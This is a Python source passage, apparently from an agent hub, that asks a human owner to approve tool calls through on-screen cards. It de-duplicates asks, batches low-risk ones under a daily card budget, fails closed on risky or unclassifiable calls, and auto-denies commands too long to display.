        future = pending_confirmations.create(rid, owner=pending_confirmations.owner_key(ws))
        answer = None
        try:
            await ws.send_json(request)
            answer = (await future) is True
            return answer
        finally:
            pending_confirmations.discard(rid)
            if getattr(ws, "is_fan", False):
                # Answered once on one device: tell every attached UI to dismiss the card. The same goes for a card nobody
                # answered in time (``wait_for`` cancels this coroutine, so ``answer`` is still None): without it the
                # card stays under "Needs you" after the hub gave up, and a late click answers nothing.
                try:
                    await ws.send_json({"type": "confirm_resolved", "request_id": rid,
                                        "approved": answer is True,
                                        **({"timed_out": True} if answer is None else {})})
                except Exception:  # noqa: BLE001 - dismissal is a nicety
                    pass
    confirm.screen = True        # an on-screen card (voice can never answer it): see approval_record()
    return confirm


class AskBatched(Exception):
    """A low-risk ask over the daily card cap: batched into the digest, not shown, not run, not declined."""


_open_asks: dict[tuple, "asyncio.Future"] = {}


def _ask_key(request: dict) -> tuple:
    """Two asks are the same only when the tool, the card text, the reason, the device AND the exact frozen arguments
    are identical: one owner answer must never cover a call whose arguments differ from what was shown."""
    call = _call_var.get()
    try:
        frozen = fingerprint(str(request.get("tool", "")), dict(call.args or {}), request.get("target_device")) if call else ""
    except Exception:  # noqa: BLE001 - cannot fingerprint: a key unique to this request, so nothing is ever shared
        frozen = str(request.get("request_id", ""))
    return (str(request.get("tool", "")), str(request.get("command", "")), str(request.get("reason", "")),
            str(request.get("target_device") or ""), frozen or str(request.get("request_id", "")))


def _is_always_confirm_ask(request: dict) -> bool:
    """AC asks (risky tools, home security, protected paths, self-governance) are never batched. Fails closed: when it
    cannot be classified it counts as always-confirm."""
    try:
        if str(request.get("risk") or "none") != "none":
            return True
        call = _call_var.get()
        if call is None:
            return True
        from hub.autonomy import gate
        return gate.is_always_confirm(gate.build_call(str(request.get("tool", "")), dict(call.args or {})))
    except Exception:  # noqa: BLE001
        return True


def _low_risk_over_card_cap(request: dict) -> bool:
    """True when today's cards are at the cap: this low-risk ask is recorded for the digest (and the single batch card
    is shown once a day) instead of getting a card of its own."""
    try:
        from hub.autonomy import cardbudget
        if not cardbudget.over_cap():
            return False
        first = cardbudget.held_today() == 0
        cardbudget.hold("ask", str(request.get("tool", "")), str(request.get("command", "")),
                        "daily card budget spent")
        if first:
            from datetime import datetime, timezone
            from hub import events
            cardbudget.note_card(cardbudget.KIND_NOTE)
            events.publish("proactive", {"type": "proactive", "card": {
                "id": "batch-" + uuid.uuid4().hex[:8],
                "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"), "level": "info",
                "title": lines.pick("digest.batch.title"),
                "body": lines.pick("digest.batch.body"),
                "reason": "card budget", "actions": [{"id": "dismiss", "label": "Dismiss"}], "kind": "digest_batch"}})
        return True
    except Exception:  # noqa: BLE001 - cannot tell: show the card (the asker is never silently dropped)
        log.warning("card budget check failed", exc_info=True)
        return False


def _count_confirm_card() -> None:
    from hub.autonomy import cardbudget
    cardbudget.note_card(cardbudget.KIND_CONFIRM)


def card_confirmer(publish: Callable[[dict], Any] | None = None) -> Confirmer:
    """Confirmer for socket-less (autonomous) tasks: the question is published
    as a ``proactive`` card with Approve/Deny; ``proactive_action`` resolves it
    (see ``hub.proactive.engine.handle_action``). No answer within the timeout
    is a denial (request_confirmation owns the timeout)."""
    from datetime import datetime, timezone
    from hub import events

    async def confirm(request: dict) -> bool:
        key = _ask_key(request)
        dup = _open_asks.get(key)
        if dup is not None and not dup.done():
            kind, val = await asyncio.shield(dup)          # the same ask is already on screen: one card, one answer
            if kind == "err":
                raise val
            return val is True
        if not _is_always_confirm_ask(request) and _low_risk_over_card_cap(request):
            raise AskBatched("held for your digest: today's card budget is spent, so this low-risk ask was not shown "
                             "as a card and was not run (it was not declined)")
        shared: asyncio.Future = asyncio.get_running_loop().create_future()
        _open_asks[key] = shared
        try:
            answer = await _confirm_once(request)
        except asyncio.CancelledError:
            if not shared.done():
                shared.set_result(("ok", False))
            raise
        except Exception as exc:
            if not shared.done():
                shared.set_result(("err", exc))
            raise
        else:
            if not shared.done():
                shared.set_result(("ok", answer))
            return answer
        finally:
            if _open_asks.get(key) is shared:
                _open_asks.pop(key, None)

    async def _confirm_once(request: dict) -> bool:
        rid = request["request_id"]
        _count_confirm_card()
        card = {
            "id": rid,
            "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "level": "warn",
            "title": CARD_TITLE,
            "body": str(request.get("command", ""))[:CARD_SUMMARY_LIMIT],
            "reason": str(request.get("reason", ""))[:300],
            "why_human": request.get("why_human") or human_why(request.get("reason")),
            "actions": [{"id": "approve", "label": "Approve"}, {"id": "deny", "label": "Deny"}],
            "kind": "confirmation",
        }
        command = str(request.get("command", ""))
        if len(command) > CARD_SUMMARY_LIMIT:
            # Never let a human approve what the card cut off: refuse, and say so on the card.
            card["body"] = (command[:CARD_SUMMARY_LIMIT] + "\n"
                            + TRUNCATED_MARK.format(n=len(command) - CARD_SUMMARY_LIMIT) + " - denied automatically")
            card["actions"] = []
            try:
                res = publish(card) if publish is not None else events.publish(
                    "proactive", {"type": "proactive", "card": card})
                if asyncio.iscoroutine(res):
                    await res
            except Exception:  # noqa: BLE001 - the refusal stands either way
                log.warning("could not publish the truncation-refusal card", exc_info=True)
            return False
        future = pending_confirmations.create(rid)
        pending_confirmations.register_card(rid)
        origin, target = pending_confirmations.card_route()
        if origin or target:     # W3 audit M1: only the hub's own / freshest-input device may answer this card
            pending_confirmations.register(rid, origin, target)
        try:
            if publish is None and not events.has_subscriber("proactive"):
                log.warning("confirmation card %s for %s has no subscribed client; it will be "
                            "denied when it times out", rid, request.get("tool"))
            if publish is not None:
                res = publish(card)
                if asyncio.iscoroutine(res):
                    await res
            else:
                events.publish("proactive", {"type": "proactive", "card": card})
            return (await future) is True
        finally:
            pending_confirmations.discard(rid)
    return confirm


def merge_reasons(*reasons: str | None) -> str:
    """Join confirmation reasons with '; ', dropping repeats (BUG-17: the taint gate
    and the risk gate can both say "content from email/... is in context").
    Order is preserved; comparison ignores case and whitespace."""
    out: list[str] = []
    seen: set[str] = set()
    for r in reasons:
        for part in str(r or "").split(";"):
            part = " ".join(part.split())
            key = part.casefold().rstrip(".")
            if part and key not in seen:
                seen.add(key)
                out.append(part)
    return "; ".join(out)


def with_reason(base: Confirmer, extra: str) -> Confirmer:
    """Wrap ``base`` so the request it shows carries an additional reason."""
    async def confirm(request: dict) -> bool:
        merged = dict(request)
        merged["reason"] = merge_reasons(request.get("reason"), extra)
        _human = human_why(merged["reason"])
        if _human:
            merged["why_human"] = _human
        return await base(merged)
    confirm.screen = bool(getattr(base, "screen", False))
    return confirm
